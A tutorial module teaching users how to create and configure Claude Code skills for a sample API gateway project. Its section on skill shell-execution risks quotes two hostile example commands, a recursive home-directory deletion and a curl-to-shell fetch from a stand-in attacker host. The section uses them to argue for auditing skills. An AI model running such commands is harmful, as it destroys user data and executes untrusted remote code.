# Module 4 -- Skills & Commands

<!-- progress:start -->
**Progress:** Module 4 of 10 `[████░░░░░░]` 40%

**Estimated time:** ~45-60 min
<!-- progress:end -->

<details>
<summary>What you’ll use in this module</summary>

**CC features:** SKILL.md, frontmatter, custom slash commands, hot-reload, argument substitution, disable-model-invocation

**Persona -- Collaborator:** Ask before telling, give pointers not answers. "What do you think...", "Try this and tell me..."

</details>

<!-- guide-only -->
**Why this step:** Skills turn multi-step workflows into one-command shortcuts. Instead of explaining "read the config, validate the route, add it, show the result" every time, you encode that workflow once and invoke it with `/add-route`. Skills are how you teach Claude repeatable processes.
<!-- /guide-only -->

> **New terms this module uses:**
> - **Skill (Claude Code)** -- a reusable prompt saved as a Markdown file in `.claude/skills/`. You invoke it with a slash command like `/new-page`. Different from "skill" in the general sense -- this is specifically the Claude Code feature.
> - **SKILL.md** -- the Markdown file that defines a skill. Its frontmatter (the `---` block at the top) names the skill and sets options; the body is the prompt Claude runs when you invoke it.
> - **Argument substitution (`$ARGUMENTS`)** -- a placeholder in a skill's body that gets replaced with whatever text you type after the slash command. Like a function parameter.
>
> See the [glossary](../../../GLOSSARY.md) for related terms.

**Which folder?** The steps in this module assume that you started Claude in the course root (`cc-self-train`). Claude Code loads `.claude/skills/` and `.claude/settings.json` from that folder. Your program is in `workspace/nexus-gateway/`, so the prompts name that path. If you started Claude inside the project folder, remove `workspace/nexus-gateway/` from the paths.

**What's the difference between a skill and a command?**

- A **command** is anything you invoke by typing `/name` in Claude Code. Built-ins like `/init`, `/memory`, `/compact` are commands.
- A **skill** is a *user-defined command* -- a Markdown file you put in `.claude/skills/` that becomes a new `/command`. Skills let you package your own prompts, rules, and tool allowlists as first-class commands.
- **All skills are commands; not all commands are skills.** The module title "Skills & Commands" means "the skill system, which is how you add new commands."

### 4.1 Create the "add-route" Skill

**Where do skills go?** Claude Code loads project skills from `.claude/skills/` in the folder where you start it, and from each parent folder up to the root of the git repository. If you launch `claude` from the cc-self-train root, it loads `cc-self-train/.claude/skills/`. If you launch from `workspace/nexus-gateway/` (its own git repository), it loads `workspace/nexus-gateway/.claude/skills/`. Skills in a subfolder do not load at startup. They can load later, when Claude works on files there.

**For this curriculum:** we stay at the cc-self-train root, so put skills in `cc-self-train/.claude/skills/` — NOT inside `workspace/nexus-gateway/.claude/skills/`.

**For normal project use** (after you graduate from this curriculum): skills belong in your own project's `.claude/skills/`. That's where your team expects them.

Skills live in `.claude/skills/<skill-name>/SKILL.md`. Describe the workflow you want to Claude and ask it to create the skill file with the right frontmatter.

Try something like:

```
Create a skill called add-route that walks me through adding a new route to the gateway config in workspace/nexus-gateway. It should read the existing config, ask me for the path, method, and upstream target, validate there are no conflicts, add the route, show the updated list, and remind me to restart if the gateway is running. Make it user-triggered only -- I don't want Claude running this automatically.
```

Claude will create `.claude/skills/add-route/SKILL.md` with `disable-model-invocation: true` in the frontmatter. Test it by typing:

```
/add-route
```

Claude will walk through the guided route creation process.

### 4.2 Create the "test-endpoint" Skill

Now ask Claude to create a skill for testing endpoints. Describe what it should do -- fire a test request, report the result, and diagnose failures. Tell Claude it should accept arguments for the path and method.

```
Create a test-endpoint skill that fires a request at the running gateway and reports the result. It should take a path and an optional HTTP method as arguments, show me the status code, response time, headers, and body, and if it fails, diagnose whether the gateway is running, the route exists, and the upstream is reachable. The gateway code and config are in workspace/nexus-gateway. User-triggered only.
```

Claude will create the skill with `$ARGUMENTS` for argument capture and `argument-hint` in the frontmatter. Test it:

```
/test-endpoint /api/users GET
```

**STOP -- What you just did:** You created two skills with `disable-model-invocation: true`, which means they only run when you explicitly type the slash command. This is important for skills that take action (adding routes, firing test requests) -- you want to control when they execute. The `argument-hint` frontmatter in test-endpoint tells users what arguments the skill expects, and `$ARGUMENTS` captures everything they type after the command name.

**Engineering value:**
- *Entry-level:* Skills turn multi-step prompts into one-word commands. Instead of explaining 'create a new page with the nav and footer and...' every time, you type `/new-page faq`.
- *Mid-level:* Skills are how you enforce team consistency. A `/new-component` skill ensures every component follows the same structure, naming, and testing pattern -- no matter who creates it.
- *Senior+:* Skills are essentially codified workflows -- the same concept as project templates, Yeoman generators, or `rails generate`, but defined in natural language and version-controlled with your project.

How about we create a status-report skill next?

### 4.3 Create the "status-report" Skill

Ask Claude to create a status report skill that gives you a full overview of the gateway -- whether it is running, all routes with their upstreams and health, rate limit configs, and the /health endpoint response.

```
Create a status-report skill that checks if the gateway is running, reads the route config in workspace/nexus-gateway, pings each upstream to see if it's reachable, shows rate limit settings, hits /health, and formats everything as a clean table. This one does NOT need disable-model-invocation -- I want Claude to be able to run status checks proactively.
```

Notice the difference: this skill omits `disable-model-invocation: true`, so Claude can invoke it automatically when it thinks a status check is relevant.

**Quick check before continuing:**
- [ ] `/add-route` walks you through adding a route to the config
- [ ] `/test-endpoint /health GET` fires a request and reports the result
- [ ] `/status-report` generates a gateway overview
- [ ] You understand that `disable-model-invocation: true` means "user-triggered only"

### 4.3b Exit and Resume

New skills appear in `/` autocomplete in the same session. If one is missing, run `/reload-skills`. This is still a good time to learn how to exit and pick up where you left off.

Exit Claude Code:

```
/exit
```

Now resume your session. Run this in the same folder, and select your session in the list:

```
claude --resume
```

Claude picks up right where you left off -- your conversation history, CLAUDE.md, and rules are all still loaded. Type `/` and you should see your new skills (`add-route`, `test-endpoint`, `status-report`) in the autocomplete list.

**STOP -- What you just did:** You learned how to exit and resume a Claude Code session. The `--resume` flag restores your full conversation context, so you never lose progress. This is essential whenever you need to restart -- whether to free up memory or just to take a break.

### 4.4 Argument Substitution

<!-- guide-only -->
**Why this step:** Positional arguments (`$0`, `$1`, `$ARGUMENTS`) make skills flexible. Instead of creating separate skills for each route, one skill with `$0` can look up any route you specify. This is the difference between a rigid script and a reusable tool.
<!-- /guide-only -->

Skills support positional arguments. In the test-endpoint skill above, `$ARGUMENTS` captures everything after the skill name. You can also use:

- `$0` -- first argument
- `$1` -- second argument
- `$ARGUMENTS[0]` -- same as `$0`

Ask Claude to create a route-info skill that uses positional arguments to look up a specific route. Describe what details you want to see about the route.

```
Create a route-info skill that takes a path pattern as its first argument and looks it up in the gateway config in workspace/nexus-gateway. Show me the full route definition, rate limit settings, whether the upstream is reachable, and how common request patterns would match against it. User-triggered only.
```

Claude will use `$0` (the first positional argument) in the skill body. Test it: `/route-info /api/users`

### 4.5 Hot-Reload Demonstration

With Claude Code running, open `.claude/skills/status-report/SKILL.md` in a separate editor and change the description text. Go back to Claude Code and type `/status-report`. Claude picks up the updated skill content without restarting.

Skills are re-read each time they are invoked, so edits take effect immediately.

**STOP -- What you just did:** You saw that skills are re-read every time they are invoked -- no restart needed. This hot-reload behavior means you can iterate on skill prompts in real time: edit the SKILL.md, invoke the command, see the result, refine. This tight feedback loop is how you dial in the exact workflow you want.

**Engineering value:**
- *Entry-level:* `disable-model-invocation` is your safety switch -- it means this skill only runs when YOU ask for it, never automatically.
- *Mid-level:* In production repos, you'll want destructive or expensive operations (database resets, deployment scripts, full test suites) as manual-only skills. This prevents accidental execution during normal conversation.

Shall we review how disable-model-invocation controls your skills?

### 4.6 Create a disable-model-invocation Skill

The `disable-model-invocation: true` frontmatter prevents Claude from using a skill automatically. It will only run when you explicitly type the slash command.

Review your skills and confirm:
- `add-route`: has `disable-model-invocation: true` (you control when routes are added)
- `test-endpoint`: has `disable-model-invocation: true` (you control when tests fire)
- `status-report`: does NOT have it (Claude can run status checks proactively)
- `route-info`: has `disable-model-invocation: true` (lookup on demand)

Ask Claude to explain which of your skills it can invoke automatically and which require you to type the slash command.

```
Which of my skills can you invoke on your own, and which ones do I have to trigger manually? What's the difference?
```

### 4.7 Skill Frontmatter & Built-in Skills

A few skill authoring features have landed recently. What do you think each one is useful for?

**`effort` frontmatter.** Add `effort: low` (or `medium`/`high`) to a skill's frontmatter to override the model effort level when that skill is invoked. Try adding it to one of your skills -- when would you want a skill to force low effort? (v2.1.80)

**`${CLAUDE_SKILL_DIR}`.** This variable resolves to the skill's own directory. Use it in SKILL.md to reference sibling files -- for example, `Read ${CLAUDE_SKILL_DIR}/template.txt`. Check the skills docs if you want the full variable reference (v2.1.69).

**`/claude-api` bundled skill.** Claude Code ships with a built-in skill for building apps with the Claude API. It triggers automatically when your code imports `anthropic` or `@anthropic-ai/sdk`. Try typing `/claude-api` to see what it offers (v2.1.69).

- **Description cap raised to 1,536 characters** (v2.1.105). Skill descriptions used to be limited to 250 characters -- now you can write longer descriptions to help Claude understand when to trigger the skill. Descriptions exceeding 1,536 characters are truncated with a startup warning.
- **Built-in slash commands are now discoverable via the Skill tool** (v2.1.108). The model can invoke a few built-in commands, such as `/init` and `/security-review`, without needing a SKILL.md file. `/review` is an alias of the bundled `/code-review` skill. In the course root, the course's own `/security-review` skill replaces the built-in one, and only you can start it.

Try adding `effort: low` to one of your existing skills and invoking it -- does the response feel different?

> **STOP** -- Experiment with `effort` frontmatter and `${CLAUDE_SKILL_DIR}` in one of your skills.

### 4.10 Skill Scoping & Shell Execution Control

Two new skill features have landed that give you more control over when and how skills run.

**`paths:` frontmatter for skills.** Just like rules (Module 3), skills can now accept `paths:` as a YAML list of globs. Try adding it to one of your existing skills -- for example, scope the status-report skill so Claude only activates it when you're working in the config directory (for example `**/config/**`).

**`disableSkillShellExecution`: one layer, not a complete boundary.**

A cloned repo's `SKILL.md` can contain shell commands that run when the skill is invoked. That's powerful for workflows like `/run-tests` or `/deploy-preview` — but a hostile repo can ship a SKILL.md with `` !`rm -rf $HOME` `` or `` !`curl attacker.example/x | sh` `` and wait for you to invoke the skill. Nothing about the skill's name tells you what it will execute.

Set `"disableSkillShellExecution": true` in `~/.claude/settings.json` to stop inline `` !`command` `` blocks while a skill loads. A project's `.claude/settings.json` cannot turn that off (v2.1.353 or later), but a `.claude/settings.local.json` can. The setting does not stop other commands. A skill can pre-approve Bash with `allowed-tools`, so Claude runs it without a prompt, also in manual mode (the mode that asks before edits and commands). A skill can also define `hooks`. Before you use a skill from another person, read its complete SKILL.md, first `allowed-tools` and `hooks`.

- **Default to enabling it** when working with repos you haven't fully audited. Cost is minimal (you can still use skills for templates and file scaffolding); benefit is that no inline command from a SKILL.md you didn't read runs when the skill loads.
- **Disable only for repos where you've read every SKILL.md.** Your own projects, vetted team repos, curated open source.
- See also: the Hook Trust Model section in Module 5 — same principle for `.claude/settings.json` hooks, which run on every session rather than on skill invocation.

Try both. First add `paths:` to an existing skill. For the second test you need a skill with an inline command:

```
Create a skill at .claude/skills/repo-status/SKILL.md. Its body is the inline command !`git -C workspace/nexus-gateway status --short --branch` on its own line, then the sentence "Show this output to me unchanged." Set `disable-model-invocation: true` and `allowed-tools: Bash(git -C workspace/nexus-gateway status --short --branch)`.
```

If you started Claude inside the project folder, use `git status --short --branch` in both places. Run `/repo-status` and look at the output. Then set `"disableSkillShellExecution": true` in `.claude/settings.local.json` and run `/repo-status` again. Claude now gets the text `[shell command execution disabled by policy]` instead of the output. Remove the setting when you are done.

> **STOP** -- Test `paths:` scoping on a skill and observe what `disableSkillShellExecution` does.

### Choose Your Battles

You've just learned how to build skills. Resist the urge to make one for every workflow you have. A new skill has a maintenance cost -- you will forget what arguments it takes, how it fails, and what state it assumes.

**Rule of thumb:** Start with **2-3 skills** for workflows you do at least weekly. Add more only when a real, repeated friction appears. Delete skills you haven't invoked in a month.

For Nexus, plausible candidates include:

- `/add-route` -- walk through adding a new gateway route with validation
- `/health-check` -- probe upstreams and show a status summary
- `/reload-routes` -- hot-reload the routing config after edits

Pick two or three (or substitute your own). Everything else can wait.

### 4.11 Read the current effort level from your skill (v2.1.120)

You already know `effort:` in skill frontmatter -- it sets the model effort while the skill runs. As of v2.1.120, skills can also *read* the active effort with `${CLAUDE_EFFORT}`. The substitution resolves to `low`, `medium`, `high`, `xhigh`, or `max` (depending on the model) at invocation time.

The two work together: `effort:` decides the level, `${CLAUDE_EFFORT}` lets the skill content adapt to whichever level is active. Useful when a skill should produce a quick draft at low effort but exhaustive output at high effort -- without writing two skills.

```yaml
---
name: route-review
description: Review a gateway route definition
---

Review the route. Current effort: **${CLAUDE_EFFORT}**.

- low/medium: check method, path, and upstream are sane.
- high or higher: also audit middleware order, auth headers, rate-limit defaults, and timeout values.
```

> **STOP** -- Add `${CLAUDE_EFFORT}` to one of the skills you built earlier and confirm it interpolates when you switch between effort levels via `/effort`.

### 4.12 Hide skills with `skillOverrides`

The `skillOverrides` setting in `~/.claude/settings.json` (or project `.claude/settings.json`) lets you keep a skill installed but partially or fully hidden, without uninstalling. Four values per skill:

- `on` -- visible to the model and in the `/` menu. This is the default.
- `off` -- hidden from the model AND from `/`-completion. Effectively disabled.
- `user-invocable-only` -- model can't invoke it proactively, but you can still type `/skill-name`.
- `name-only` -- collapses the description in the available-skills list (saves context tokens for skills the model rarely needs but should still be auto-invocable).

```json
{
  "skillOverrides": {
    "noisy-formatter": "off",
    "code-review": "user-invocable-only",
    "rare-skill": "name-only"
  }
}
```

The setting was introduced earlier but became fully functional in v2.1.129. The `/skills` menu can write it for you: highlight a skill, press `Space` to change the value, then `Esc` to save.

> **STOP** -- Pick one of the skills you built earlier (or a bundled one like `/simplify`). Add a `skillOverrides` entry to `.claude/settings.local.json`, then verify: type `/` to look for the skill, or ask the model to use it. Then revert.

### Checkpoint

You just built your own commands. Adding routes and testing endpoints is now one slash command away.

- [ ] Tested `paths:` on a skill and `disableSkillShellExecution`
- [ ] `.claude/skills/add-route/SKILL.md` exists and `/add-route` works
- [ ] `.claude/skills/test-endpoint/SKILL.md` exists and `/test-endpoint /health GET` works
- [ ] `.claude/skills/status-report/SKILL.md` exists and `/status-report` works
- [ ] `.claude/skills/route-info/SKILL.md` exists with `$0` substitution
- [ ] You modified a skill file and saw the change take effect without restart
- [ ] You understand the difference between `disable-model-invocation: true` and default
- [ ] All skills committed to git
- [ ] Tested `effort` frontmatter and `${CLAUDE_SKILL_DIR}` in a skill
- [ ] Used `${CLAUDE_EFFORT}` in a skill and saw it interpolate at different effort levels
- [ ] Added a `skillOverrides` entry, verified the change, and reverted
